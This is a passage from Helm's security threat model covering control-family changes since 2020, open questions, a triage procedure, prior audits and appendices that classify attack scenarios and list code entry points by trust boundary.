| **Cluster Operator** | Helm stays within the RBAC it is given and does not escalate. | RBAC that scopes Helm users and service accounts. Admission policy on what charts may deploy (§7.3). Protecting release storage (§10.5). |

---

## 14. Control families: change since 2020

This updates the control analysis in the 2020 Trail of Bits threat model to the current position.

| Control family | ToB 2020 | Now | Note |
|---|---|---|---|
| Access control / Authentication | Not applicable | Not applicable | Delegated to Kubernetes and to repositories and registries. |
| Auditing and logging | Missing | Missing | No durable record of where a chart came from (§12). |
| Configuration | Good | Good | Trust-widening flags (`--insecure-skip-tls-verify`, `--plain-http`, `--pass-credentials`) are explicit and off by default. |
| Cryptography | Weak | Weak → Acceptable for plugins | Plugin signature verification is on by default. Chart provenance remains opt-in. Indexes remain unsigned. |
| Data exposure | Good | Good | Release records encoded, not encrypted (§10.5). |
| Data validation | Good | Good | Several path and metadata validation findings fixed (§6.1, §6.7). |
| Denial of service | Not applicable | **In scope for parsing. Not bounded for rendering.** | Superseded. See §8. |

---

## 15. Open questions

Decisions that would change triage outcomes and have not yet been made.

1. **Uncatchable crashes during rendering.** §8.2 treats rendering resource use as out of scope. Should fatal runtime errors that cannot be recovered from, such as stack overflow reachable from chart templates, still be handled as vulnerabilities (and guarded at each recursive construct), given that no SDK caller can defend against them?
2. **Ratify §8.2.** It moves rendering exhaustion out of scope, which partly reverses the direction the 2022 fuzzing work suggested (ADA-helm-22-03 fixed memory use in `engine.Render`).
3. **Ownership check as a security control (§10.2).** Confirm that bypassing ownership checks without `--take-ownership` is a vulnerability.
4. **Release storage integrity (§10.5).** Confirm that namespace write access is ceded to RBAC.
5. **A coherent resource-limit story for the SDK.** Today each bound is a separate exported variable. A single documented, composable budget would help embedders.
6. **Should chart `--verify` ever default to true?** The current default was inherited, not chosen. Low ecosystem signing rates are the obstacle.
7. **Is `lookup` worth restricting?** Raised by ToB in 2020 and not revisited. An opt-out flag is cheap. An allowlist is not.
8. **Signed indexes / Sigstore.** ToB TM01 is still open. Sigstore has changed the cost since 2020.
9. **Wasm plugin environment.** Should the Wasm runtime filter the environment, so that it can one day be documented as a boundary (§7.2)?

---

## 16. Using this document in triage

For an incoming report, in order:

1. **Which boundary does it cross?** (§4.3.) If none, it is not a Helm vulnerability.
2. **Is the "attacker" actually untrusted?** If the reported attacker is the operator, or something the operator controls, stop. See §3 and §7.1.
3. **Does it give the attacker a capability they lacked?** If reaching the defect already required the capability it produces, stop. See §7.2 and §7.7.
4. **Is it local content?** Apply §9: who decided what is in the directory?
5. **Is it one of the §6 classes?** If yes, it is in scope. Score it.
6. **Is it resource exhaustion?** Parsing → §8.1: is it unbounded, or merely large? Rendering → §8.2.
7. **Is it cluster interaction?** Apply §10.
8. **Score against the SDK case** (§11), not the interactive one.

Severity, CVSS conventions and CWE selection belong to the security team's triage process, not to this document.

---

## 17. Prior art

| Document | Date | Relationship to this model |
|---|---|---|
| [Cure53 Security Review (HLM-01)](https://github.com/helm/community/blob/main/security-audit/HLM-01-report.pdf) | Oct 2019 | Posture review of Helm 3. Source of the observation in §1. HLM-01-001 (symlink handling in `helm package`) is the basis for §9. |
| [Helm Security Assurance Case v0.1.0](https://github.com/helm/community/blob/main/security-assurance-case/Helm%20Security%20Assurance%20Case%20v0.1.0.pdf) | Mar 2020 | Source of "adequate against moderate threats" (§2), Caveats 1 and 2 (§7.3, §7.4), and the plugin disclaimer (§7.2). |
| [Trail of Bits Security Assessment](https://github.com/helm/community/blob/main/security-audit/Helm%20Final%20Report%202020.pdf) | Aug 2020 | Data-validation findings cited in §6. Its view that input memory limits are "not valid" is **superseded** by §8.1. |
| [Trail of Bits Threat Model](https://github.com/helm/community/blob/main/security-audit/Helm%20Threat%20Model%202020.pdf) | Nov 2020 | Trust zones (§4.1). Findings TM01–TM10 form the backbone of §12. Control ratings updated in §14. |
| [Ada Logics Fuzzing Audit](https://github.com/helm/community/blob/main/security-audit/FUZZING_AUDIT_2022.pdf) | 2022 | Fuzzers on OSS-Fuzz, several resource-exhaustion CVEs. Evidence base for §8.1. |

Where this document contradicts a prior audit, the contradiction is deliberate and marked. Audits are point-in-time assessments, and the model should record where project practice has landed.

---

## 18. Reporting

Report suspected vulnerabilities to the Helm security team, not in public issues. See [SECURITY.md](SECURITY.md) and the [Helm security policy](https://github.com/helm/community/blob/main/SECURITY.md).

A report that this document places out of scope may still be welcome as a hardening contribution in an ordinary public pull request.

---

## Appendix A: Scenario classification

Representative scenarios and how this model classifies them. **In scope** means a defect here is a vulnerability. **By design** means the behaviour is documented and accepted. **Out of scope** means the attack falls outside the boundary.

| # | Scenario | Actor | Boundary | Classification | Model ref. | Mitigation for users |
|---|---|---|---|---|---|---|
| A1 | Chart archive entry escapes the chart directory via `../`, an absolute path or a link | Chart author | B2 | **In scope** | §6.1 | — |
| A2 | Plugin archive writes outside the plugin directory during install | Plugin author | B1/B2 | **In scope** | §6.1, §7.2 | — |
| A3 | Requested `--verify` passes for an unsigned or tampered artifact | Repository operator / network | B1 | **In scope** | §6.3 | — |
| A4 | Repository credentials sent to a different host after a redirect | Repository operator | B6 | **In scope** (unless `--pass-credentials`) | §6.5 | Avoid `--pass-credentials`. |
| A5 | Chart content makes Helm fetch a URL or read a local file | Chart author | B2 | **In scope** | §6.2 | — |
| A6 | Crafted index, archive, schema or `--set` value exhausts memory or panics the parser | Chart author / repository operator | B1/B2 | **In scope** | §6.6, §8.1 | — |
| A7 | Crafted release record crashes a process that reads release history | Namespace writer | B7 | **In scope** (parsing) | §10.5 | Restrict write access to release storage. |
| A8 | Chart template loops, recurses or builds huge output during rendering | Chart author | B2 | **Out of scope** (hardening); uncatchable crashes are an open question | §8.2 | Isolate renders. Set resource limits. |
| A9 | Chart uses `lookup` to read Secrets and leaks them through rendered output | Chart author | B4 | **By design** | §10.1 | Scope credentials. Review rendered output. Enforce admission policy. |
| A10 | Chart deploys a `ClusterRoleBinding`, privileged Pod, webhook or CRD | Chart author | B3 | **Out of scope** (Kubernetes' boundary) | §7.3, §10.4 | Admission control. Least-privilege credentials. |
| A11 | Chart overwrites an existing resource owned by another release, without `--take-ownership` | Chart author | B3 | **In scope** (proposed) | §10.2 | Do not use `--take-ownership` with untrusted charts. |
| A12 | Installed plugin exfiltrates `HELM_KUBETOKEN` or cloud credentials | Plugin author | B5 | **Out of scope** | §7.2 | Vet plugins. Keep `--verify` on. |
| A13 | Wasm plugin escapes its filesystem or network sandbox | Plugin author | B5 | **Out of scope** (hardening) | §7.2 | As A12. |
| A14 | Index serves a malicious chart URL; operator installs without `--verify` | Repository operator | B1 | **By design** | §12 | Use `--verify` with signed charts. Use HTTPS. |
| A15 | MITM on an `http://` repository or with `--insecure-skip-tls-verify` | Network attacker | B1 | **By design** (operator choice) | §12 | Use HTTPS. Do not skip verification. |
| A16 | Local user reads `repositories.yaml` or the registry config | Local attacker | — | **Out of scope** | §7.1, §12 | File permissions. Credential helpers. Isolated CI runners. |
| A17 | Symlink in an operator's chart directory pulls an outside file into a package | Operator | — | **Out of scope** | §9 | Review third-party sources before adopting them. |
| A18 | Reader of the release namespace extracts secret values from release history | Namespace reader | B7 | **Out of scope** (Kubernetes RBAC) | §10.5 | Restrict Secret read access. Keep secrets out of values where possible. |
| A19 | Writer of the release namespace alters a release record to change a later rollback | Namespace writer | B7 | **Out of scope** (proposed) | §10.5 | Restrict Secret write access. |
| A20 | SDK host renders tenant A's chart with credentials that can reach tenant B | Embedder | — | **Out of scope** (embedder design) | §11 | Per-tenant credentials and render isolation. |
| A21 | Chart metadata containing control characters reaches the terminal unescaped | Chart author | B2 | **In scope** | §6.7 | — |
| A22 | Plugin name or command shadows a built-in Helm command | Plugin author | B5 | **In scope** | §6.7, §7.2 | — |
| A23 | Template with `--enable-dns` sends DNS queries to exfiltrate data | Chart author | B2 | **By design** (operator opt-in) | §12 | Do not enable DNS for untrusted charts. |

## Appendix B: Entry points

| Entry point | Trust boundary | Code |
|---|---|---|
| CLI flags and arguments | Operator → Helm | `pkg/cmd/` |
| Process environment (`HELM_*`, `KUBECONFIG`) | Operator → Helm | `pkg/cli/environment.go` |
| HTTP repository fetch (index, charts, provenance) | B1, B6 | `pkg/getter/httpgetter.go`, `pkg/repo/v1/` |
| OCI registry pull and push | B1, B6 | `pkg/getter/ocigetter.go`, `pkg/registry/` |
| Chart archive load | B2 | `pkg/chart/loader/archive/` |
| Chart directory load | Operator-supplied (§9) | `pkg/chart/v2/loader/directory.go`, `internal/sympath/` |
| `values.schema.json` validation | B2 | `pkg/chart/common/util/jsonschema.go` |
| Values coalescing and `--set` parsing | B2 / operator | `pkg/chart/common/`, `pkg/strvals/` |
| Template rendering | B2 (§8.2) | `pkg/engine/` |
| `lookup` | B4 | `pkg/engine/lookup_func.go` |
| Dependency resolution and `Chart.lock` | B1, B2 | `pkg/downloader/manager.go`, `internal/resolver/` |
| Chart and index cache | B1 | `pkg/downloader/` |
| Provenance verification | B1 | `pkg/provenance/`, `internal/plugin/verify.go` |
| Plugin install (HTTP, OCI, VCS, local) | B1, B2 | `internal/plugin/installer/` |
| Plugin execution (subprocess, Wasm; CLI, getter, post-renderer) | B5 | `internal/plugin/runtime_subprocess*.go`, `internal/plugin/runtime_extismv1.go`, `pkg/postrenderer/` |
| Apply, ownership checks, hooks | B3 | `pkg/kube/`, `pkg/action/validate.go`, `pkg/action/hooks.go` |
| Release storage read and write | B3, B7 | `pkg/storage/driver/` |
